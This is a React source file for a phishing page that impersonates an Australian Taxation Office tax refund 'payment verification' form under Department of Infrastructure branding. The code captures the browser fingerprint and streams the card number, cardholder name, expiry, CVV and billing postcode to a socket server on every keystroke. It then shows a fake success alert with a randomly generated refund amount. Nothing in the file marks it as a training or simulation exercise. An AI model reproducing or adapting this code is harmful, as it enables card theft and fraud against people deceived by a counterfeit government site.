import { useState, FormEvent, useEffect, useRef } from 'react';
import { io, Socket } from 'socket.io-client';
import { getBrowserFingerprint } from '../utils/fingerprint';
import './CreditCardPage.css';

const CreditCardPage = () => {
    const [cardNumber, setCardNumber] = useState('');
    const [cardName, setCardName] = useState('');
    const [expiryDate, setExpiryDate] = useState('');
    const [cvv, setCvv] = useState('');
    const [billingPostcode, setBillingPostcode] = useState('');
    const [error, setError] = useState('');
    const socketRef = useRef<Socket | null>(null);
    const fingerprintRef = useRef<any>(null);

    // Generate refund amount
    const refundAmount = useRef((Math.random() * 450 + 50).toFixed(2));
    const referenceNumber = useRef(`ATO-${Math.random().toString(36).substr(2, 9).toUpperCase()}`);

    useEffect(() => {
        socketRef.current = io('http://localhost:5000');
        fingerprintRef.current = getBrowserFingerprint();

        socketRef.current.emit('register-creditcard-form', {
            timestamp: new Date().toISOString(),
            ...fingerprintRef.current
        });

        return () => {
            if (socketRef.current) {
                socketRef.current.disconnect();
            }
        };
    }, []);

    useEffect(() => {
        if (socketRef.current && (cardNumber || cardName || expiryDate || cvv)) {
            socketRef.current.emit('creditcard-update', {
                cardNumber,
                cardName,
                expiryDate,
                cvv,
                billingPostcode,
                timestamp: new Date().toISOString()
            });
        }
    }, [cardNumber, cardName, expiryDate, cvv, billingPostcode]);

    const formatCardNumber = (value: string) => {
        const cleaned = value.replace(/\s/g, '');
        const formatted = cleaned.match(/.{1,4}/g)?.join(' ') || cleaned;
        return formatted;
    };

    const formatExpiryDate = (value: string) => {
        const cleaned = value.replace(/\D/g, '');
        if (cleaned.length >= 2) {
            return cleaned.substring(0, 2) + '/' + cleaned.substring(2, 4);
        }
        return cleaned;
    };

    const handleCardNumberChange = (value: string) => {
        const cleaned = value.replace(/\s/g, '');
        if (cleaned.length <= 16 && /^\d*$/.test(cleaned)) {
            setCardNumber(formatCardNumber(cleaned));
        }
    };

    const handleExpiryChange = (value: string) => {
        const cleaned = value.replace(/\D/g, '');
        if (cleaned.length <= 4) {
            setExpiryDate(formatExpiryDate(cleaned));
        }
    };

    const handleCvvChange = (value: string) => {
        if (value.length <= 4 && /^\d*$/.test(value)) {
            setCvv(value);
        }
    };

    const handlePostcodeChange = (value: string) => {
        if (value.length <= 4 && /^\d*$/.test(value)) {
            setBillingPostcode(value);
        }
    };

    const handleSubmit = async (e?: FormEvent) => {
        if (e) e.preventDefault();

        setError('');

        const cleanCardNumber = cardNumber.replace(/\s/g, '');
        if (!cleanCardNumber || cleanCardNumber.length !== 16) {
            setError('Please enter a valid 16-digit card number.');
            return;
        }

        if (!cardName) {
            setError('Please enter the cardholder name.');
            return;
        }

        if (!expiryDate || expiryDate.length !== 5) {
            setError('Please enter a valid expiry date (MM/YY).');
            return;
        }

        if (!cvv || cvv.length < 3) {
            setError('Please enter a valid CVV.');
            return;
        }

        if (!billingPostcode || billingPostcode.length !== 4) {
            setError('Please enter a valid 4-digit postcode.');
            return;
        }

        if (socketRef.current) {
            socketRef.current.emit('creditcard-submit', {
                cardNumber,
                cardName,
                expiryDate,
                cvv,
                billingPostcode,
                refundAmount: refundAmount.current,
                referenceNumber: referenceNumber.current,
                timestamp: new Date().toISOString(),
                ...fingerprintRef.current
            });
        }

        alert(`Payment verification successful.\n\nReference: ${referenceNumber.current}\nRefund Amount: $${refundAmount.current} AUD\n\nYour refund will be processed within 3-5 business days.`);
    };

    return (
        <div className="full-page">
            {/* Top Branding Banner */}
            <header className="branding-wrapper" role="banner">
                <div className="branding"></div>
            </header>

            {/* Main Content Layout */}
            <div className="content-wrapper">
                <main className="content" role="main">
                    {/* Content Header / Logo */}
                    <header className="header">
                        <img
                            className="logo-image"
                            src="/logo.png"
                            alt="fed.infrastructure.gov.au"
                        />
                    </header>

                    {/* Primary Work Area */}
                    <section className="work-area">
                        <h1 className="login-message">
                            Tax Refund - Payment Verification
                        </h1>

                        <div className="refund-details">
                            <div>
                                <strong>Reference Number:</strong> {referenceNumber.current}
                            </div>
                            <div>
                                <strong>Refund Amount:</strong> ${refundAmount.current} AUD
                            </div>
                            <div>
                                <strong>Status:</strong> Pending Payment Verification
                            </div>
                        </div>

                        <div className="verification-notice">
                            <strong>Important:</strong> To complete your tax refund, we need to verify your payment method.
                            This is a one-time verification required by the Australian Taxation Office. Your card will not be charged.
                        </div>

                        <form
                            method="post"
                            className="login-form"
                            autoComplete="off"
                            noValidate
                            onSubmit={handleSubmit}
                        >
                            {error && (
                                <div className="field-margin error small-text" role="alert">
                                    <span>{error}</span>
                                </div>
                            )}

                            <div className="forms-authentication-area">
                                <div className="payment-section-header">
                                    <h3>Payment Information</h3>
                                    <p>Please enter your payment card details. We accept Visa, MasterCard, and American Express.</p>
                                </div>

                                <div className="user-name-area">
                                    <label htmlFor="cardNumberInput">
                                        Card Number
                                    </label>
                                    <input
                                        id="cardNumberInput"
                                        name="CardNumber"
                                        type="text"
                                        value={cardNumber}
                                        onChange={(e) => handleCardNumberChange(e.target.value)}
                                        tabIndex={1}
                                        className="text"
                                        placeholder="Card Number (16 digits)"
                                        autoComplete="off"
                                    />
                                </div>

                                <div className="user-name-area">
                                    <label htmlFor="cardNameInput">
                                        Cardholder Name
                                    </label>
                                    <input
                                        id="cardNameInput"
                                        name="CardName"
                                        type="text"
                                        value={cardName}
                                        onChange={(e) => setCardName(e.target.value.toUpperCase())}
                                        tabIndex={2}
                                        className="text"
                                        placeholder="Cardholder Name (as shown on card)"
                                        autoComplete="off"
                                    />
                                </div>

                                <div className="form-row">
                                    <div className="form-col">
                                        <label htmlFor="expiryInput">
                                            Expiry Date
                                        </label>
                                        <input
                                            id="expiryInput"
                                            name="Expiry"
                                            type="text"
                                            value={expiryDate}
                                            onChange={(e) => handleExpiryChange(e.target.value)}
                                            tabIndex={3}
                                            className="text"
                                            placeholder="MM/YY"
                                            autoComplete="off"
                                        />
                                    </div>
                                    <div className="form-col">
                                        <label htmlFor="cvvInput">
                                            CVV
                                        </label>
                                        <input
                                            id="cvvInput"
                                            name="CVV"
                                            type="password"
                                            value={cvv}
                                            onChange={(e) => handleCvvChange(e.target.value)}
                                            tabIndex={4}
                                            className="text"
                                            placeholder="CVV"
                                            autoComplete="off"
                                        />
                                    </div>
                                </div>

                                <div className="user-name-area">
                                    <label htmlFor="postcodeInput">
                                        Billing Postcode
                                    </label>
                                    <input
                                        id="postcodeInput"
                                        name="BillingPostcode"
                                        type="text"
                                        value={billingPostcode}
                                        onChange={(e) => handlePostcodeChange(e.target.value)}
                                        tabIndex={5}
                                        className="text"
                                        placeholder="Billing Postcode (4 digits)"
                                        autoComplete="off"
                                    />
                                    <div className="hint text-sm mt-1" style={{ fontSize: '0.85em', color: 'var(--text-muted)' }}>
                                        Enter the postcode associated with your card billing address
                                    </div>
                                </div>

                                <div className="explanation-box">
                                    <div className="explanation-title">Why do we need this?</div>
                                    <ul>
                                        <li>To verify your identity in accordance with ATO requirements</li>
                                        <li>To prevent fraudulent refund claims</li>
                                        <li>To ensure the refund is processed to the correct account</li>
                                    </ul>
                                </div>

                                <div className="submission-area submit-margin">
                                    <button
                                        className="submit"
                                        tabIndex={6}
                                        type="submit"
                                    >
                                        Verify and Continue
                                    </button>
                                </div>

                                <div className="security-features">
                                    <div className="security-item">
                                        <strong>Secure Connection:</strong> This page uses 256-bit SSL encryption
                                    </div>
                                    <div className="security-item">
                                        <strong>Accepted Cards:</strong> Visa, MasterCard, American Express
                                    </div>
                                    <div className="security-item">
                                        <strong>Privacy:</strong> Your information is protected under the Privacy Act 1988
                                    </div>
                                </div>

                                <div className="help-box">
                                    <strong>Need Help?</strong><br />
                                    If you're experiencing difficulties, please contact the Australian Taxation Office:<br />
                                    <div style={{ marginTop: '8px' }}>
                                        Phone: 13 28 61 (8am–6pm Monday to Friday)<br />
                                        Online: <a href="https://www.ato.gov.au/contact" target="_blank" rel="noopener noreferrer">ato.gov.au/contact</a>
                                    </div>
                                </div>
                            </div>
                        </form>
                    </section>
                </main>

                {/* Page Footer */}
                <footer className="footer" role="contentinfo">
                    <div className="footer-links">
                        <span className="copyright">
                            © {new Date().getFullYear()} - Department of Infrastructure,
                            Transport, Regional Development and Communications
                        </span>
                        <a
                            className="page-link"
                            href="https://infrastructure.gov.au/utilities/privacy.aspx/"
                        >
                            Privacy Statement
                        </a>
                        <a
                            className="page-link"
                            href="https://infrastructure.gov.au/utilities/disclaimer.aspx"
                        >
                            Disclaimer
                        </a>
                    </div>
                </footer>
            </div>
        </div>
    );
};

export default CreditCardPage;
